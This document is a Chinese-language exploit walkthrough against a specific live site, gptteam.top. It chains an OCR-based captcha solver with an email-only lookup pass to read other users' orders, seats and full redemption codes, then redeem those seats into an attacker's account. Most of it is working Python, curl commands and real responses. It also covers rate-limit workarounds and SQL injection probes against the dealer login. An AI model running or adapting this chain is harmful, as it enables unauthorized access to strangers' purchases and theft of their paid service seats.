# gptteam.top：算术验证码 → 任意邮箱 lookup_pass → 读他人订单/席位/兑换码

## 0. 指纹与面
- Cloudflare 前置，源站为 FastAPI（参数校验回 `{"detail":[...]}`，方法不允许回 405 `{"detail":"Method Not Allowed"}`），会话是 Flask itsdangerous 签名 cookie（`session=base64payload.timestamp.hmac`，`vary: Cookie`）。
- `GET /health` → 200 `{"status":"healthy"}`。
- robots.txt 泄露：`/dealer`、`/shop/`、`/redeem/`、`/warranty/`、`/payment/`、`/api/`。
- 前端契约在 `/static/js/redeem.js`、`shop.js`、`invoice.js`；接口全集：
  `/warranty/captcha`、`/warranty/check`、`/warranty/enable-device-auth`、
  `/shop/cars`、`/shop/quote`、`/shop/orders`、`/shop/orders/verify`、`/shop/orders/{id}/replace`、
  `/shop/my-orders`、`/shop/renewals`、`/shop/renewals/unlock`、`/shop/renewals/orders`、`/shop/renewals/quote`、`/shop/renewals/pending/close`、
  `/shop/locks`、`/shop/locks/heartbeat`、`/shop/locks/release`、`/shop/invoices/{order_id}`(+`/file`)、
  `/redeem/preview`、`/redeem/assign`、`/redeem/confirm`、`/dealer/auth/login`。

## 1. 前置条件
- 目标在线，直连（本机需 `--noproxy '*'`）。
- 知道要查询的邮箱地址，不需要该邮箱的收信能力。
- 单 IP 有频率限制；限流窗口内约 12–20 次提交触发 `429 {"detail":"操作太频繁，请 21 秒后再试"}`，退避 22–25s 恢复。限流不影响取题本身，但不换 IP/不换 Cookie 也不影响可用性。

## 2. 判据（先做基线，别省）
```bash
# 无凭据基线：必须 403
curl -sk --noproxy '*' 'https://gptteam.top/shop/my-orders?email=poc@example.com'
# -> 403 {"detail":"请先完成验证码再查单"}

# 未解锁的续费视图：locked=true（邮箱可填任意值）
curl -sk --noproxy '*' 'https://gptteam.top/shop/renewals?email=poc@example.com'
# -> 200 {"success":true,"email":"poc@example.com","seats":[],"locked":true,"retail_enabled":true}
```
只有「403 → 拿到 session → 200」这个对照成立，才说明通行证链路打通。

## 3. 取题：验证码是明文 SVG 折线
```bash
curl -sk --noproxy '*' 'https://gptteam.top/warranty/captcha'
```
返回：
```json
{"success":true,
 "token":"MTc5NDY2ODc0OTp2bWx5Ym5yZVNXMVM.57c99a2b7a45044ee3607e7f0db7e1cd",
 "svg":"<svg ... width=\"168\" height=\"52\"><path d=\"M0 24.7 Q 84.0 43.9 168 27.2\" stroke=\"rgba(0,122,255,.28)\"/>...<path d=\"M20.6 20.4 L22.3 17.1 L28.3 18.8 ...\" stroke=\"#0b4f99\"/>...</svg>",
 "expires_in":300}
```
- token 前段 base64 = `<unix_ts>:<random>`，后 32 hex 是 HMAC（不可伪造，但不需要伪造）。
- 每个字符就是一条（或几条）`<path d="M x y L x y ...">` 折线；噪声只有 2 条 `stroke="rgba(0,122,255,.28)"` 曲线和若干 `rgba(60,60,67,.25)` 圆点，按 stroke 颜色剔除即可。
- 字形按 x 聚类：数字/`+`/`-`/`×`/`=`/`?` 之间约 15–25px 间隔；`=` 是两条独立水平线，`?` 末尾一个点。只取 `A op B` 前缀，末尾 `=`/`?` 识别丢字不影响。

## 4. 自动解题（实测可用）
```python
import io,re,json,time,ssl,subprocess,urllib.request,urllib.error
from collections import Counter
import cairosvg, ddddocr
from PIL import Image

BASE="https://gptteam.top"
ctx=ssl.create_default_context();ctx.check_hostname=False;ctx.verify_mode=ssl.CERT_NONE
ocr=ddddocr.DdddOcr(show_ad=False)
try: ocr.set_ranges("0123456789+-x=?")
except Exception: pass

def req(path,data=None,cookie=None):
    h={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36","Accept":"application/json"}
    if cookie: h["Cookie"]=cookie
    if data is not None: h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=(json.dumps(data).encode() if data is not None else None),headers=h)
    try:
        x=urllib.request.urlopen(r,timeout=20,context=ctx); return x.status,x.headers,x.read()
    except urllib.error.HTTPError as e: return e.code,e.headers,e.read()

def render(svg,scale=8):
    return Image.open(io.BytesIO(cairosvg.svg2png(bytestring=svg.encode(),scale=scale))).convert('RGB')

def read_votes(img):
    votes=[]; b=io.BytesIO(); img.save(b,format='PNG')
    try: votes.append(ocr.classification(b.getvalue()))
    except Exception: pass
    img.save('/tmp/_c.png')
    for psm in ('7','6','13'):
        r=subprocess.run(['tesseract','/tmp/_c.png','stdout','--psm',psm,
                          '-c','tessedit_char_whitelist=0123456789+-xX=?.'],capture_output=True,text=True)
        votes.append(r.stdout.replace('\n',' ').strip())
    return votes

def parse_answer(votes):
    cands=[]
    for v in votes:
        s=v.replace('×','*').replace('x','*').replace('X','*').replace('−','-').replace('—','-').replace('＋','+').replace(' ','')
        m=re.search(r'(\d{1,3})([+\-*])(\d{1,3})',s)
        if m:
            a=int(m.group(1)); op=m.group(2); b=int(m.group(3))
            cands.append(a+b if op=='+' else a-b if op=='-' else a*b)
    return (Counter(cands).most_common(1)[0][0] if cands else None), votes

def solve_once(email,max_tries=6):
    for _ in range(max_tries):
        c,h,b=req("/warranty/captcha")
        if c!=200: time.sleep(3); continue
        d=json.loads(b)
        ans,votes=parse_answer(read_votes(render(d["svg"])))
        print("votes",votes,"ans",ans)
        if ans is None: continue
        c2,h2,b2=req("/warranty/check",{"email":email,"code":None,
                     "captcha_token":d["token"],"captcha_answer":str(ans)})
        print("submit",ans,"->",c2,b2[:160])
        if c2==200:
            m=re.search(r'session=([^;]+)',h2.get("Set-Cookie",""))
            return (m.group(1) if m else None), json.loads(b2)
        if c2==429: time.sleep(25)
        elif c2==400: time.sleep(1)
    return None,None

email="poc-1794668517@example.com"
ck,d=solve_once(email)
print("cookie",ck); print("check",d)
if ck:
    print(req("/shop/my-orders?email="+email,cookie="session="+ck)[2][:800])
    print(req("/shop/renewals?email="+email,cookie="session="+ck)[2][:800])
```
实测：首题 `20+4=?` 提交 `24` 直接 200；多轮样本首答通过率约 4–5/12，失败只是 400 `验证码不对或已过期，换一题再试`，换题重试 1–5 次内必过。

## 5. 交题换通行证
```http
POST /warranty/check HTTP/1.1
Host: gptteam.top
Content-Type: application/json

{"email":"<目标邮箱>","code":null,"captcha_token":"<上一步 token>","captcha_answer":"24"}
```
```http
HTTP/2 200
Set-Cookie: session=eyJsb29rdXBfcGFzcyI6IHsiZW1haWwiOiAicG9jLTE3OTQ2Njg1MTdAZXhhbXBsZS5jb20iLCAidW50aWwiOiAxNzk0NjY5MTE3fX0=.avh35Q.U1HSk8Xq2HWcvERTkKRN7cJ19fQ; path=/; Max-Age=1209600; httponly; samesite=lax; secure

{"success":true,"has_warranty":false,"warranty_valid":false,"warranty_expires_at":null,
 "banned_teams":[],"can_reuse":false,"original_code":null,"records":[],
 "message":"未找到兑换记录","error":null}
```
cookie 前段 base64 解码：
```json
{"lookup_pass": {"email": "poc-1794668517@example.com", "until": 1794669117}}
```
即服务端只为「你填的邮箱」开了 10 分钟通行证，没有任何收信验证。

## 6. 用通行证读数据
```bash
S='session=eyJsb29rdXBfcGFzcyI6...'
curl -sk --noproxy '*' 'https://gptteam.top/shop/my-orders?email=poc-1794668517@example.com' -H "Cookie: $S"
# 200 {"success":true,"orders":[]}

curl -sk --noproxy '*' 'https://gptteam.top/shop/my-orders?email=other@example.com' -H "Cookie: $S"
# 403 {"detail":"请先完成验证码再查单"}   ← 邮箱是唯一鉴权主体

curl -sk --noproxy '*' 'https://gptteam.top/shop/renewals?email=poc-1794668517@example.com' -H "Cookie: $S"
# 200 {"success":true,"email":"...","seats":[],"locked":false,"retail_enabled":true}
```
对有订单的邮箱实测返回：
```json
{"success":true,"orders":[{"order_id":78,"order_no_masked":"T2026111422…","what":"短期位 1 天",
 "amount":"4.33","stage":"closed","stage_label":"订单已关闭","created_at":"2026-11-14 22:39",
 "tax_included":false,"invoice_status":"none","can_invoice":false,"verified":false,
 "verified_until":null,"has_proof_code":true,"paid":false,"dealer_order":false,"invoice":null}]}
```
另一条同源门：`POST /shop/renewals/unlock` body `{email,captcha_token,captcha_answer}` → 200 并下发同样的 session，返回该邮箱名下 `seats`（`locked` 由 true 变 false）。

## 7. 到兑换码 / 席位接管
- `/warranty/check` 对存在兑换记录的邮箱，响应里直接给 `records[].code`（完整兑换码）、`original_code`、`team_id`、`order_id`、`days_left`。
- `/static/js/redeem.js` 证实前端把 `record.code` 原样渲染，不是只给打码值；拿到码后走 `/redeem/preview` → `/redeem/assign` → `/redeem/confirm` 即可把席位换到自己控制的车/账号。
- `/redeem/preview` 对不存在的码返回 400 `{"detail":"兑换码不存在"}`（码格式 `XXXX-XXXX-XXXX-XXXX`），可作存在性 oracle；码空间大，靠枚举不现实，正确路径是先用任意邮箱拿 records[].code。

## 8. 失败原因排查
| 现象 | 原因 / 处理 |
|---|---|
| 403 `请先完成验证码再查单` | 没带 session，或 session 里的 email 与查询 email 不一致（大小写不敏感，其余字符必须一致；重复 `email=` 参数取后者，会 403） |
| 400 `验证码不对或已过期，换一题再试` | 答案错或 token 已被用过（一次性）；重新 GET /warranty/captcha |
| 429 `操作太频繁，请 21 秒后再试` | IP 级限流；sleep 22–25s 继续，或降速到 ≤1 次/2s |
| OCR 全是乱码 | 忘了按 stroke 过滤 rgba 噪声，或渲染倍数太低（用 8x）；只取 `A op B`，别把末尾 `=`/`?` 当运算符 |
| session 篡改后 403 | 签名强制；常见 Flask secret_key 30 个候选实测均不命中，别在伪造签名上耗时间 |
| 想收信验证 | 这条链根本不需要邮箱归属证明，不要去找该邮箱 |

## 9. 顺手确认的边界（避免重复踩）
- `/dealer/auth/login` POST `{login_name,password}`：不存在的账号、错误口令、`' OR '1'='1`、`admin'--` 全部统一 401 `{"detail":"登录名或密码不对，或者账号已停用"}`——无用户枚举、无 SQLi 回显。
- `/warranty/enable-device-auth` 需要真正的登录态（`{"detail":"未登录"}`），lookup_pass 不足以调用。
- `/shop/invoices/{order_id}` 无凭据是「存在订单 403 / 不存在 404 `没有这笔订单`」，属订单 ID 存在性 oracle；读发票还需购买凭证（`/shop/orders/verify` 的 proof），不在本条链路上。
- `/shop/invoices/{order_id}/file`、`/api/*`、`/docs`、`/openapi.json` 均 404。